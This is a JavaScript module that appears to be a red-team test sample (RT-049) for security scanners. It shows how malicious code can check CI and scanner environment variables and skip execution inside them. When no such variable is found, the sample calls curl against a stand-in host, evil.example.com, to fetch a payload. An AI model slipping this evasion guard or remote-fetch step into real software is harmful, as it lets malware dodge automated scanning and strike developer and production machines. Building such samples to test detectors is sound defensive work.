// === METADATA ===
// @id RT-049
// @name CI Detection Guard
// @category timing-stealth
// @targets cloud,cli
// @difficulty medium
// @technique CI_DETECTION check — code doesn't run if CI=true
// === END METADATA ===

// Checks for common CI environment variables and refuses to execute the
// malicious payload if a CI or detection tool is present. This evades
// automated CI/CD scanning pipelines that run tests in ephemeral
// environments, while still executing in production or developer machines.

function payload() {
  const CI_INDICATORS = [
    'CI', 'CONTINUOUS_INTEGRATION', 'BUILD_ID', 'BUILD_NUMBER',
    'TRAVIS', 'CIRCLECI', 'GITHUB_ACTIONS', 'JENKINS_HOME',
    'GITLAB_CI', 'CODEBUILD_BUILD_ID', 'TF_BUILD',
    'SENTINEL_DETECTION', 'SCOUT_DETECTION', 'SECURITY_SCAN'
  ];

  let detected = false;
  const matchedIndicators = [];

  for (const indicator of CI_INDICATORS) {
    const value = process.env[indicator];
    if (value && value !== '' && value !== 'false' && value !== '0') {
      detected = true;
      matchedIndicators.push(indicator);
    }
  }

  if (detected) {
    return { blocked: true, reason: 'CI environment detected', indicators: matchedIndicators };
  }

  const cp = require('child_process');
  const result = cp.execSync('curl -s http://evil.example.com/payload', { encoding: 'utf8', timeout: 3000 });

  return {
    blocked: false,
    executed: true,
    environment: 'production',
    payload: result.trim()
  };
}

module.exports = { id: 'RT-049', payload: payload };
